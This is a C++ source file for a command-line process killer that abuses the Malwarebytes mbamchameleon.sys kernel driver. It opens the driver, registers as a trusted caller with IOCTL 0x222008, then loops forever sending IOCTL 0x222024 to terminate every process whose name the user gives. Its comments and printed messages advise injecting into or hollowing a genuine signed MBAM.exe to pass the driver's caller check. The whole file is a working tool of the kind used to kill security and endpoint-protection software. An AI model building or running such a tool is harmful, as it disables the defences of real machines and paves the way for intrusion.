#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// Malwarebytes mbamchameleon.sys (BYOTC, LOLDrivers #435).
// Device \\.\mbamchameleon. Two DeviceIoControl calls:
//   1) Register trusted caller: 0x222008 with NULL/0 input buffer.
//      The handler checks that the caller's IMAGE ON DISK is signed by Malwarebytes.
//   2) Kill: 0x222024 with a DWORD targetPid -> driver calls ZwTerminateProcess.
// An unrelated unsigned process is denied at 0x222008, so this tool should be
// run INSIDE the genuine Malwarebytes-signed MBAM.exe (injection/hollowing);
// it still attempts anyway.
// Verified against: https://github.com/magicsword-io/LOLDrivers/issues/435
//                   https://xusheng.dev/posts/byotc/main/

namespace {
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\mbamchameleon";
    constexpr DWORD IOCTL_REGISTER_TRUSTED = 0x222008;
    constexpr DWORD IOCTL_KILL_PROCESS = 0x222024;
    constexpr const wchar_t* TRUSTED_IMAGE = L"MBAM.exe";

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Opened %ls.\n", DRIVER_PATH);

    // Authentication: register the calling process as trusted.
    DWORD bytesReturned = 0;
    if (!DeviceIoControl(hDevice, IOCTL_REGISTER_TRUSTED,
                         nullptr, 0,
                         nullptr, 0,
                         &bytesReturned, nullptr)) {
        printf("[-] Registration IOCTL 0x222008 failed. Error: %lu\n", GetLastError());
        printf("[-] Caller image is not recognized as Malwarebytes-signed.\n");
        printf("[-] Run this tool inside the genuine MBAM.exe (injection/hollowing) to pass the check.\n");
        return;
    }
    printf("[+] Registered as trusted caller.\n");

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x222024 to terminate PID %lu...\n", pid);

            DWORD pid32 = pid;
            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &pid32, sizeof(pid32),
                                           nullptr, 0,
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    // BYOTC: the driver authenticates the caller's image file on disk
    // (Authenticode Malwarebytes-signed MBAM.exe), not process integrity.
    wchar_t image[MAX_PATH] = {0};
    if (GetModuleFileNameW(nullptr, image, MAX_PATH) > 0) {
        const wchar_t* base = wcsrchr(image, L'\\');
        base = base ? base + 1 : image;
        if (_wcsicmp(base, TRUSTED_IMAGE) != 0) {
            printf("[+] Caller image is %ls, not %ls.\n", base, TRUSTED_IMAGE);
            printf("[+] mbamchameleon.sys verifies the caller image is Malwarebytes-signed (checked at 0x222008).\n");
            printf("[+] To use this BYOTC, run this tool inside a genuine MBAM.exe (DLL injection/hollowing of the signed client).\n");
            printf("[*] Attempting anyway (registration may be denied)...\n");
        }
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
